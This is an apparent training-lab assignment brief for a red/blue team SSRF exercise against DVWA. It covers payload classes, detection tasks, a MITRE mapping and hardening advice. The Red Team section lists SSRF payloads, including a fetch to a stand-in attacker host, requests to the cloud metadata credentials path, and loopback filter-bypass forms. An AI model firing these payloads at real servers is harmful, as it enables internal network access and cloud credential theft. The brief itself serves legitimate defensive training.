# Scenario 07 — Server-Side Request Forgery (SSRF) (assignment)

**Status: open assignment — not yet solved.** This is the brief for both teams.

- **Red Team:** AbuGoukh (Kali) — runs the attack and supplies the sanitized logs
- **Blue Team:** *open* — builds and tunes the detections
- **Target:** DVWA on Ubuntu (training target only)

## The weakness
SSRF abuses a feature that makes the **server** fetch a URL the client controls. When that URL is not validated, the attacker makes the server issue requests on their behalf — reaching resources the attacker cannot reach directly: loopback services, other hosts on the internal network, and the cloud **instance metadata** endpoint (which can hand back IAM credentials).

DVWA has no dedicated "SSRF" module, so this scenario uses DVWA's **File Inclusion** endpoint as the SSRF-capable vector: at the low security level with `allow_url_include` on, `?page=<url>` makes the server perform a **remote fetch** (RFI → server-side request forgery). The `page=` parameter stands in for any "fetch this URL" feature (link preview, webhook, PDF/screenshot renderer, avatar-by-URL, import-from-URL).

```
GET /dvwa/vulnerabilities/fi/?page=http://<attacker-controlled-url>
```

## 🔴 Red Team task (AbuGoukh)
Run four SSRF classes through the fetch parameter and record each payload + the response:

1. **Basic / outbound** — make the server fetch an attacker-controlled URL (`page=http://ATTACKER_HOST/ssrf-canary`) and confirm the inbound hit on your own listener.
2. **Internal-service access** — point the fetch at loopback and RFC1918 (`127.0.0.1`, `10.x`, `192.168.x`, `172.16–31.x`), plus filter-bypass forms (decimal IP `2130706433`, `127.1`, `[::1]`).
3. **Cloud metadata** — `page=http://169.254.169.254/latest/meta-data/` and `.../iam/security-credentials/`. In the lab this points at an isolated/mock metadata responder — **retrieved credentials are not exfiltrated or reused.**
4. **Blind / OOB** — when nothing is reflected, confirm via a DNS/HTTP callback to an out-of-band domain you control, and via a redirect bypass.

Then **capture & sanitize logs** — pull the Apache `access.log` lines the attack produced, replace your real source IP with `ATTACKER_IP`, strip any real internal IPs / hostnames / tokens / VM config, and commit them under `attack/` for the Blue Team.

See `attack/run-attack.sh` for the methodology (set `TARGET_IP`; placeholders only, run only against your own isolated DVWA).

## 🔵 Blue Team task (open)
Build and tune detections for this scenario from the Red Team's sanitized logs. See `detection/README.md` for the signals to cover and `detection/wazuh_rules.xml` for starter Wazuh rules. Two vantage points to correlate:
- **Request in** — access-log `page=`/`url=` parameters pointing at internal ranges or `169.254.169.254`.
- **Request out** — the server itself making an outbound connection to a loopback / RFC1918 / metadata address it never normally contacts (the higher-fidelity signal).

## MITRE ATT&CK
| Technique | ID | Where it applies |
|-----------|----|------------------|
| Exploit Public-Facing Application | `T1190` | Initial exploitation of the vulnerable fetch feature |
| Cloud Instance Metadata API | `T1552.005` | Reading `169.254.169.254/...` to steal IAM credentials (class 3) |
| Network Service Discovery | `T1046` | Using SSRF to enumerate internal hosts/ports (class 2) |
| Proxy: Internal Proxy | `T1090.001` | The server relaying attacker requests into the internal network |

## Workflow
Red runs the attack and commits the sanitized logs → the Blue Team owner writes the detection rules → Red re-runs so the owner can confirm the alerts fire and tune them → map to MITRE ATT&CK and document together.

## Hardening note (for the write-up)
Deny by default and allow-list fetch destinations by host **and** resolved IP (re-validate each redirect hop); block link-local + RFC1918 ranges at the app's HTTP client and the egress firewall; normalize URLs before validating (reject decimal/octal/hex/`@`-authority forms); disable unneeded schemes (`file://`, `gopher://`, `dict://`); enforce **IMDSv2** (token required, hop limit 1) with least-privilege instance roles.

All IPs and tokens are placeholders. Training targets only — no real infrastructure details.
